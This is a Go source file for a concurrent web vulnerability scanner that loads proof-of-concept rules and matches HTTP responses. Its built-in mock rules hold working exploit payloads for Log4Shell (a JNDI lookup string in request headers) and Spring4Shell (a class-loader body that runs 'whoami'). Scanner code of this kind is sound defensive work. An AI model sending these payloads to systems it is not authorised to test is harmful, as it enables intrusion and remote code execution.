package vuln

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"yokantest2/internal/utils"
)

// Vulnerability 漏洞信息
type Vulnerability struct {
	ID                string            `json:"id"`                 // 漏洞ID
	Name              string            `json:"name"`               // 漏洞名称
	Severity          string            `json:"severity"`           // 严重程度(critical/high/medium/low)
	Description       string            `json:"description"`        // 漏洞描述
	Type              string            `json:"type"`               // 漏洞类型
	CVEID             string            `json:"cve_id"`             // CVE编号
	AffectedComponent string            `json:"affected_component"` // 受影响组件
	AffectedVersion   string            `json:"affected_version"`   // 受影响版本
	Remediation       string            `json:"remediation"`        // 修复建议
	ReferenceLinks    []string          `json:"reference_links"`    // 参考链接
	RequestData       map[string]string `json:"request_data"`       // 请求数据
	ResponseData      map[string]string `json:"response_data"`      // 响应数据
	Target            string            `json:"target"`             // 目标URL
	Timestamp         time.Time         `json:"timestamp"`          // 发现时间戳
}

// POC 漏洞验证POC
type POC struct {
	ID           string   `json:"id"`           // POC ID
	Name         string   `json:"name"`         // POC名称
	Type         string   `json:"type"`         // POC类型(yaml/go/python/nuclei)
	Description  string   `json:"description"`  // 描述
	Severity     string   `json:"severity"`     // 严重程度
	Tags         []string `json:"tags"`         // 标签
	Rules        []Rule   `json:"rules"`        // 规则
	Content      string   `json:"content"`      // POC内容
	Author       string   `json:"author"`       // 作者
	CVEID        string   `json:"cve_id"`       // CVE编号
	References   []string `json:"references"`   // 参考链接
	Fingerprints []string `json:"fingerprints"` // 关联指纹
}

// Rule POC规则
type Rule struct {
	Method          string            `json:"method"`           // 请求方法
	Path            string            `json:"path"`             // 请求路径
	Headers         map[string]string `json:"headers"`          // 请求头
	Body            string            `json:"body"`             // 请求体
	FollowRedirects bool              `json:"follow_redirects"` // 是否跟随重定向
	Matchers        []Matcher         `json:"matchers"`         // 匹配器
}

// Matcher 规则匹配器
type Matcher struct {
	Type      string   `json:"type"`      // 匹配类型(status/header/body/regex)
	Part      string   `json:"part"`      // 匹配部分
	Words     []string `json:"words"`     // 匹配字符
	Regex     []string `json:"regex"`     // 正则表达式
	Status    []int    `json:"status"`    // 状态码
	Condition string   `json:"condition"` // 条件(and/or)
}

// ScanOptions 扫描选项
type ScanOptions struct {
	POCPath            string   `json:"poc_path"`            // POC路径
	Concurrency        int      `json:"concurrency"`         // 并发数
	Timeout            int      `json:"timeout"`             // 超时时间(秒)
	UserAgent          string   `json:"user_agent"`          // User-Agent
	Tags               []string `json:"tags"`                // 要使用的POC标签
	Severity           []string `json:"severity"`            // 要使用的漏洞严重度
	TargetFingerprints []string `json:"target_fingerprints"` // 目标指纹
}

// Scanner 漏洞扫描器
type Scanner struct {
	options ScanOptions
	client  *http.Client
	pocs    []POC
	initErr error
}

// NewScanner 创建新的漏洞扫描器
func NewScanner(options ScanOptions) (*Scanner, error) {
	// 设置默认值
	if options.Concurrency <= 0 {
		options.Concurrency = 10
	}
	if options.Timeout <= 0 {
		options.Timeout = 30
	}
	if options.UserAgent == "" {
		options.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36"
	}
	if options.POCPath == "" {
		options.POCPath = "data/pocs"
	}

	// 创建HTTP客户端
	baseTransport := &http.Transport{
		MaxIdleConns:        100,
		MaxIdleConnsPerHost: 100,
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
		},
	}
	transport, clientErr := utils.CreateManagedHTTPTransport(baseTransport, utils.ManagedTransportOptions{
		TrafficClass: utils.ProxyClassTargetProbe,
	})
	client := &http.Client{
		Timeout:   time.Duration(options.Timeout) * time.Second,
		Transport: baseTransport,
	}
	if clientErr == nil {
		client.Transport = transport
	} else {
		client = utils.NewFailingHTTPClient(time.Duration(options.Timeout)*time.Second, clientErr)
	}

	// 加载POC
	pocs, err := loadPOCs(options.POCPath)
	if err != nil {
		// 如果加载失败，使用内置的POC
		pocs = getMockPOCs()
	}

	// 根据选项筛选POC
	filteredPOCs := filterPOCs(pocs, options)

	return &Scanner{
		options: options,
		client:  client,
		pocs:    filteredPOCs,
		initErr: clientErr,
	}, nil
}

// ScanTarget 扫描单个目标
func (s *Scanner) ScanTarget(ctx context.Context, target string, fingerprints []string) ([]Vulnerability, error) {
	if s.initErr != nil {
		return nil, s.initErr
	}
	var vulnerabilities []Vulnerability
	var mutex sync.Mutex
	var wg sync.WaitGroup

	// 创建工作池
	semaphore := make(chan struct{}, s.options.Concurrency)

	// 根据指纹筛选POC
	targetPOCs := s.filterPOCsByFingerprints(fingerprints)

	// 如果没有特定指纹的POC，使用所有POC
	if len(targetPOCs) == 0 {
		targetPOCs = s.pocs
	}

	for _, poc := range targetPOCs {
		// 检查上下文是否取消
		select {
		case <-ctx.Done():
			return vulnerabilities, ctx.Err()
		default:
			wg.Add(1)
			semaphore <- struct{}{} // 获取令牌

			go func(p POC) {
				defer func() {
					<-semaphore // 释放令牌
					wg.Done()
				}()

				// 执行POC检测
				vuln, found := s.executePOC(ctx, target, p)
				if found {
					mutex.Lock()
					vulnerabilities = append(vulnerabilities, vuln)
					mutex.Unlock()
				}
			}(poc)
		}
	}

	wg.Wait()
	return vulnerabilities, nil
}

// ScanTargets 批量扫描目标
func (s *Scanner) ScanTargets(ctx context.Context, targets map[string][]string) (map[string][]Vulnerability, error) {
	results := make(map[string][]Vulnerability)
	var mutex sync.Mutex
	var wg sync.WaitGroup

	// 创建工作池
	semaphore := make(chan struct{}, s.options.Concurrency)

	for target, fingerprints := range targets {
		// 检查上下文是否取消
		select {
		case <-ctx.Done():
			return results, ctx.Err()
		default:
			wg.Add(1)
			semaphore <- struct{}{} // 获取令牌

			go func(t string, fps []string) {
				defer func() {
					<-semaphore // 释放令牌
					wg.Done()
				}()

				// 扫描单个目标
				vulns, err := s.ScanTarget(ctx, t, fps)
				if err == nil && len(vulns) > 0 {
					mutex.Lock()
					results[t] = vulns
					mutex.Unlock()
				}
			}(target, fingerprints)
		}
	}

	wg.Wait()
	return results, nil
}

// executePOC 执行单个POC检测
func (s *Scanner) executePOC(ctx context.Context, target string, poc POC) (Vulnerability, bool) {
	// 创建漏洞对象
	vuln := Vulnerability{
		ID:             poc.ID,
		Name:           poc.Name,
		Severity:       poc.Severity,
		Description:    poc.Description,
		Type:           "web",
		CVEID:          poc.CVEID,
		ReferenceLinks: poc.References,
		Target:         target,
		RequestData:    make(map[string]string),
		ResponseData:   make(map[string]string),
		Timestamp:      time.Now(),
	}

	// 遍历POC规则
	for _, rule := range poc.Rules {
		// 构造请求URL
		url := target
		if !strings.HasPrefix(rule.Path, "/") {
			url = fmt.Sprintf("%s/%s", strings.TrimSuffix(target, "/"), rule.Path)
		} else {
			url = fmt.Sprintf("%s%s", strings.TrimSuffix(target, "/"), rule.Path)
		}

		// 创建请求
		req, err := http.NewRequestWithContext(ctx, rule.Method, url, strings.NewReader(rule.Body))
		if err != nil {
			continue
		}

		// 设置请求头
		req.Header.Set("User-Agent", s.options.UserAgent)
		for k, v := range rule.Headers {
			req.Header.Set(k, v)
		}

		// 发送请求
		client := s.client
		if rule.FollowRedirects {
			// 创建临时客户端，允许重定向
			client = &http.Client{
				Timeout:   s.client.Timeout,
				Transport: s.client.Transport,
			}
		} else {
			// 创建临时客户端，禁止重定向
			client = &http.Client{
				Timeout:   s.client.Timeout,
				Transport: s.client.Transport,
				CheckRedirect: func(req *http.Request, via []*http.Request) error {
					return http.ErrUseLastResponse
				},
			}
		}

		resp, err := client.Do(req)
		if err != nil {
			continue
		}

		// 记录请求和响应信息
		vuln.RequestData["method"] = rule.Method
		vuln.RequestData["url"] = url
		vuln.RequestData["headers"] = fmt.Sprintf("%v", rule.Headers)
		vuln.RequestData["body"] = rule.Body

		vuln.ResponseData["status_code"] = fmt.Sprintf("%d", resp.StatusCode)

		// 读取响应体
		body, err := io.ReadAll(io.LimitReader(resp.Body, 1048576)) // 限制读取1MB
		resp.Body.Close()

		if err != nil {
			continue
		}

		responseBody := string(body)

		// 检查是否匹配
		matched := false
		for _, matcher := range rule.Matchers {
			switch matcher.Type {
			case "status":
				for _, status := range matcher.Status {
					if resp.StatusCode == status {
						matched = true
						break
					}
				}
			case "header":
				if matcher.Part != "" {
					headerValue := resp.Header.Get(matcher.Part)
					for _, word := range matcher.Words {
						if strings.Contains(headerValue, word) {
							matched = true
							break
						}
					}
				}
			case "body":
				for _, word := range matcher.Words {
					if strings.Contains(responseBody, word) {
						matched = true
						break
					}
				}
			}

			// 如果已匹配并且条件是OR，或者未匹配并且条件是AND，退出循环
			if (matched && matcher.Condition == "or") || (!matched && matcher.Condition == "and") {
				break
			}
		}

		// 如果匹配到漏洞，返回结果
		if matched {
			return vuln, true
		}
	}

	return vuln, false
}

// filterPOCsByFingerprints 根据指纹筛选POC
func (s *Scanner) filterPOCsByFingerprints(fingerprints []string) []POC {
	if len(fingerprints) == 0 {
		return s.pocs
	}

	var filteredPOCs []POC
	for _, poc := range s.pocs {
		for _, fp := range poc.Fingerprints {
			for _, targetFp := range fingerprints {
				if strings.EqualFold(fp, targetFp) {
					filteredPOCs = append(filteredPOCs, poc)
					break
				}
			}
		}
	}

	return filteredPOCs
}

// loadPOCs 从文件夹加载POC
func loadPOCs(path string) ([]POC, error) {
	var pocs []POC

	// 遍历POC文件夹
	err := filepath.Walk(path, func(filePath string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}

		// 只处理JSON文件
		if !info.IsDir() && strings.HasSuffix(info.Name(), ".json") {
			file, err := os.Open(filePath)
			if err != nil {
				return err
			}
			defer file.Close()

			var poc POC
			decoder := json.NewDecoder(file)
			if err := decoder.Decode(&poc); err != nil {
				return err
			}

			pocs = append(pocs, poc)
		}

		return nil
	})

	return pocs, err
}

// filterPOCs 根据选项筛选POC
func filterPOCs(pocs []POC, options ScanOptions) []POC {
	if len(options.Tags) == 0 && len(options.Severity) == 0 && len(options.TargetFingerprints) == 0 {
		return pocs
	}

	var filteredPOCs []POC
	for _, poc := range pocs {
		// 按标签筛选
		if len(options.Tags) > 0 {
			tagMatch := false
			for _, tag := range poc.Tags {
				for _, optionTag := range options.Tags {
					if strings.EqualFold(tag, optionTag) {
						tagMatch = true
						break
					}
				}
				if tagMatch {
					break
				}
			}

			if !tagMatch {
				continue
			}
		}

		// 按严重程度筛选
		if len(options.Severity) > 0 {
			severityMatch := false
			for _, severity := range options.Severity {
				if strings.EqualFold(poc.Severity, severity) {
					severityMatch = true
					break
				}
			}

			if !severityMatch {
				continue
			}
		}

		// 按指纹筛选
		if len(options.TargetFingerprints) > 0 {
			fpMatch := false
			for _, fp := range poc.Fingerprints {
				for _, targetFp := range options.TargetFingerprints {
					if strings.EqualFold(fp, targetFp) {
						fpMatch = true
						break
					}
				}
				if fpMatch {
					break
				}
			}

			if !fpMatch {
				continue
			}
		}

		filteredPOCs = append(filteredPOCs, poc)
	}

	return filteredPOCs
}

// getMockPOCs 获取模拟POC
func getMockPOCs() []POC {
	// 简单的模拟POC，实际应使用更完整的POC库
	return []POC{
		{
			ID:           "CVE-2021-44228",
			Name:         "Apache Log4j Remote Code Execution",
			Type:         "nuclei",
			Description:  "Apache Log4j2 远程代码执行漏洞",
			Severity:     "critical",
			Tags:         []string{"rce", "log4j", "apache"},
			CVEID:        "CVE-2021-44228",
			References:   []string{"https://nvd.nist.gov/vuln/detail/CVE-2021-44228"},
			Fingerprints: []string{"Apache", "Java", "Log4j"},
			Rules: []Rule{
				{
					Method: "GET",
					Path:   "/",
					Headers: map[string]string{
						"User-Agent":    "${jndi:ldap://127.0.0.1:1389/a}",
						"X-Api-Version": "${jndi:ldap://127.0.0.1:1389/a}",
					},
					Matchers: []Matcher{
						{
							Type:      "body",
							Words:     []string{"java.lang.Exception", "JNDI", "IOException"},
							Condition: "or",
						},
					},
				},
			},
		},
		{
			ID:           "CVE-2022-22965",
			Name:         "Spring Framework RCE",
			Type:         "nuclei",
			Description:  "Spring Framework远程代码执行漏洞",
			Severity:     "critical",
			Tags:         []string{"rce", "spring", "java"},
			CVEID:        "CVE-2022-22965",
			References:   []string{"https://nvd.nist.gov/vuln/detail/CVE-2022-22965"},
			Fingerprints: []string{"Spring", "Java"},
			Rules: []Rule{
				{
					Method: "POST",
					Path:   "/",
					Headers: map[string]string{
						"Content-Type": "application/x-www-form-urlencoded",
					},
					Body: "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(%22j%22))%20%7B%20Runtime.getRuntime().exec(%22whoami%22)%3B%20%7D",
					Matchers: []Matcher{
						{
							Type:      "status",
							Status:    []int{200, 500},
							Condition: "or",
						},
					},
				},
			},
		},
	}
}
